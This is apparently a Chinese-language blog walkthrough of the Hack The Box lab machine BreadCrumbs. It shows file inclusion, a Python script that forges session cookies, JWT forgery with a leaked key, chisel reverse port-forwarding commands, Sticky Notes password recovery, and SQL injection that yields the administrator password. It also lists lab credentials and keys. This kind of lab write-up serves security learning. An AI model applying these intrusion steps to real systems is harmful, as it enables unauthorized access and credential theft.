---
title: "HTB · BreadCrumbs"
published: 2024-10-11T14:18:00.000+00:00
description: "值得注意的服务：ssh\\http\\smb\\mysql smb： http: 看起来是个搜索框，可能是sql注入？ fuzz好像没有： 目录扫描，发现登录框： 发现很多用户名： 似乎是存放cookie的地方： 同时发现，疑似文件包含： 根据报"
category: "HTB"
tags: ["Windows", "Web漏洞", "Bypass"]
draft: false
lang: zh_CN
---
## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

![](./img-04.webp)

## 获取立足点

值得注意的服务：ssh\http\smb\mysql

smb：

![](./img-05.webp)

http:

看起来是个搜索框，可能是sql注入？

![](./img-06.webp)

fuzz好像没有：

![](./img-07.webp)

目录扫描，发现登录框：

![](./img-08.webp)

发现很多用户名：

![](./img-09.webp)

似乎是存放cookie的地方：

![](./img-10.webp)

同时发现，疑似文件包含：

![](./img-11.webp)

根据报错，看样子是有了：

![](./img-12.webp)

成功读取cookie.php:

![](./img-13.webp)

查看login.php的源码：

![](./img-14.webp)

似乎authController.php才是负责身份控制的：

![](./img-15.webp)

发现数据文件：

![](./img-16.webp)

发现账号密码：

![](./img-17.webp)

但是不允许登录：

![](./img-18.webp)

看来得代码审计了，目前的用户为cxk1，在登录后台有个我们感兴趣的功能，叫做文件管理：

![](./img-19.webp)

读取它：

简单解读，可以发现，这个页面需要用户名为paul的用户才可以访问：

![](./img-20.webp)

返回认证相关功能的代码，我们可以伪造，也就是cookie.php的内容：

这里面只需要提供账号名，我们就可以伪造了：

![](./img-21.webp)

结合上面的文件管理功能，我们可以伪造paul用户的身份凭证：

![](./img-22.webp)

代码如下：

```
import hashlib
import random

def makesession(username):
    max_index = len(username) - 1
    seed = random.randint(0, max_index)
    key = "s4lTy_stR1nG_" + username[seed] + "(!528./9890"
    session_cookie = username + hashlib.md5(key.encode()).hexdigest()

    return session_cookie

# 测试示例
username = "paul"
session_cookie = makesession(username)
print("Generated Session Cookie:", session_cookie)
```

![](./img-23.webp)

生成是生成了，但是无法操作成功：

换成别人的成功了：

```
from requests import get
from hashlib import md5

username = "paul"

for i in username:
   key = "s4lTy_stR1nG_" + i + "(!528./9890"
   sessid = username + md5(key.encode()).hexdigest()
   cookie = { "PHPSESSID" : sessid }
   resp = get("http://10.10.10.228/portal/php/files.php", cookies=cookie,
allow_redirects=False)
   if resp.status_code != 302:
      print(f"Valid session ID: {sessid}")

```

替换成功后就成功看到了文件管理功能：

![](./img-24.webp)

但是提示权限不足：

![](./img-25.webp)

看来是之前就看到了的jwt的问题了，但是jwt的key，我们是可以看到的，就可以伪造：

6cb9c1a2786a483ca5e44571dcc5f3bfa298593a6376ad92185c3258acd5591e

![](./img-26.webp)

伪造出来为：

eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjp7InVzZXJuYW1lIjoicGF1bCJ9fQ.7pc5S1P76YsrWhi_gu23bzYLYWxqORkr0WtEz_IUtCU

看样子是哪里报错了？

![](./img-27.webp)

好像是有拦截：

![](./img-28.webp)

![](./img-29.webp)

smbserver好像失败了：

![](./img-30.webp)

那就nishang powershell：

妈的，服了，还有检测，拦截了

![](./img-31.webp)

## 提权

这里的思路，大概如下：

1、登录mysql

2、信息收集

先看第一个把：

这个功能要实现，需要端口转发：

kali执行：

./chisel server -p 6666 --reverse

![](./img-32.webp)

windows执行：

./chisel.exe client -v 10.10.16.5:6666 R:0.0.0.0:1234:127.0.0.1:1234

![](./img-33.webp)

这样，windows的3306就映射到了kali的8888端口：

发现密码hash：

![](./img-34.webp)

但是爆破不出来：

![](./img-35.webp)

呐只能接着看了：

最后在这里发现密码：

![](./img-36.webp)

通过ssh直接登录：

![](./img-37.webp)

上winpeass:

好像不给运行：

![](./img-38.webp)

其实web是有权限下载和运行的，但是之前看了一眼systeminfo，感觉也没那么容易，继续信息收集把，刚刚的桌面上有一个文件：

![](./img-39.webp)

有一些有趣的信息：

未授权？

密码管理？

![](./img-40.webp)

Microsoft Store Sticky Notes是便签，他说在进行中，网上进行搜索，发现可以恢复：

[https://blog.csdn.net/sinat_40801052/article/details/123448412](https://blog.csdn.net/sinat_40801052/article/details/123448412)

![](./img-41.webp)

![](./img-42.webp)

把文件传输到kali:

![](./img-43.webp)

双击打开即可：

development: fN3)sN5Ee@g

![](./img-44.webp)

登录成功：

![](./img-45.webp)

发现信息：

![](./img-46.webp)

好像是个解密的程序：

![](./img-47.webp)

应该是可以获得administrator的密码：

![](./img-48.webp)

但是得逆向，通过strings的信息：

Requesting decryption key from cloud...

Account: Administrator

http://passmanager.htb:1234/index.php

method=select&username=administrator&table=passwords

在主机上查看也可以看到1234端口开放

![](./img-49.webp)

再次转发出来：

![](./img-50.webp)

使用curl模拟发包：

curl http://passmanager.htb:1234/index.php -d 'method=select&username=administrator&table=passwords'

获得aeskey:k19D193j.<19391(

![](./img-51.webp)

那么这里其实很容易想到sql注入，其实也是web页面嘛：

![](./img-52.webp)

查库名：

![](./img-53.webp)

查表名：

![](./img-54.webp)

查列名：

![](./img-55.webp)

查数据：

![](./img-56.webp)

拿到加密的密码和aes_key了，没有偏移量，在线解密即可：

p@ssw0rd!@#$9890./

![](./img-57.webp)

![](./img-58.webp)

## 总结

这台靶机巨烫手，从开始的web渗透开始，到最后的提权。

web渗透的核心是文件包含+代码审计，算是常规考点，但是代码熟悉程度确实是个难点，不是很容易可以写出session的脚本，幸好还有jwt的知识基础，还算容易的绕过。

随后是文件上传，上传需要进行一些修改，否则会被干，以及反弹shell，nishang的脚本也会被干，需要稍微修改一下代码。

中间走了弯路，mysql5的hash加密方式，没有爆出来，随后是信息收集，成功获得第一个合法用户密码。

桌面的工作进程文件，提示存在微软便签，里面存放了明文密码，但是已经被删除，后面通过查询资料，恢复密码，kali可以直接解析，查看即可，获得第二个合法用户密码。

最后是C盘目录下的非常规目录，找到一个Linux程序，通过strings简单的逆向，可以发现一个web服务，但是仅在127.0.0.1地址开放，需要进行端口转发，通过转发出来，发现该服务是给程序来进行aes_key查询的，通过该方式有很明显的查询痕迹，通过sql注入，成功获取到了aes加密的密码，通过aes_key来解密该密码，即可获得administrator的密码。

总体来说，这个靶机考点很多，包括：文件包含、代码审计、端口转发、简单免杀绕过、简单逆向、JWT、SQL注入、AES加密算法，一定的脚本编写能力